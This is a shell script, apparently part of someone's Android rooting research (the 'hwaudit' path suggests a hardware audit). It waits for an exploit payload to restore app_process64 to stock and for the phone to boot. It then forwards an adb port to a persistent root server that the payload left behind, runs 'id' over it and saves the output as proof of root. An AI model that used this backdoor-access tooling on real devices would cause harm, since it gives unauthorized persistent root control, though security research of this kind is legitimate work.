#!/bin/sh
# v9 watcher: phase1 detect self-restore (app64 back to stock + marker),
# phase2 wait for boot_completed, phase3 adb forward -> root shell -> id.
A="/home/leone/platform-tools/adb -s YOUR_DEVICE_SERIAL"
EXP=0ca25e6a42e76c751e1a53b9fa7635ca1fccc3db7779a442282c21902ac8852a

echo "v9 watcher start: $(date +%H:%M:%S)"

# phase 1: restore detected when app64 = stock (payload restored it)
i=0
while [ $i -lt 600 ]; do
  s=$(timeout 15 $A shell 'sha256sum /system/bin/app_process64 | cut -d" " -f1' 2>/dev/null | tr -d '\r')
  if [ "$s" = "$EXP" ]; then
    echo "PHASE1 RESTORED at $(date +%H:%M:%S) (poll $i)"
    break
  fi
  i=$((i+1))
  sleep 3
done
[ "$i" -ge 600 ] && { echo "PHASE1_TIMEOUT no restore in 30min"; exit 1; }

# marker file (proof payload completed its flow)
timeout 15 $A shell 'ls -la /data/dalvik-cache/u466.ok 2>&1' | head -1

# phase 2: wait for framework (system_server back = homescreen path done)
i=0
while [ $i -lt 60 ]; do
  b=$(timeout 15 $A shell 'getprop sys.boot_completed' 2>/dev/null | tr -d '\r')
  ss=$(timeout 15 $A shell 'pidof system_server' 2>/dev/null | tr -d '\r')
  if [ "$b" = "1" ] && [ -n "$ss" ]; then
    echo "PHASE2 BOOTED at $(date +%H:%M:%S) system_server=$ss (waited $((i*5))s)"
    break
  fi
  i=$((i+1))
  sleep 5
done
[ "$i" -ge 60 ] && echo "PHASE2_TIMEOUT (server may still be up, trying anyway)"

# phase 3: connect to the surviving root server
timeout 20 $A forward --remove-all 2>/dev/null
fwd=$(timeout 20 $A forward tcp:39545 localabstract:u466 2>&1)
echo "forward: $fwd"
sleep 1
python3 - <<'PYEOF'
import socket, time
try:
    s = socket.create_connection(("127.0.0.1", 39545), timeout=10)
    s.settimeout(8)
    time.sleep(0.4)
    try:
        print("BANNER:", repr(s.recv(4096)[:200]))
    except Exception as e:
        print("no banner:", e)
    s.sendall(b"id; echo EXIT=$?\n")
    time.sleep(1.5)
    out = b""
    try:
        while True:
            d = s.recv(4096)
            if not d:
                break
            out += d
            if b"EXIT=" in out:
                break
    except Exception:
        pass
    print("ROOT_OUT:", out.decode(errors="replace"))
    with open("/home/leone/hwaudit/uar/ROOT_PROOF_V9.txt", "w") as f:
        f.write("v9 root shell over adb forward (phone ALSO fully booted)\n")
        f.write(out.decode(errors="replace"))
    s.close()
except Exception as e:
    print("CONNECT_FAILED:", e)
PYEOF
echo "v9 watcher done: $(date +%H:%M:%S)"
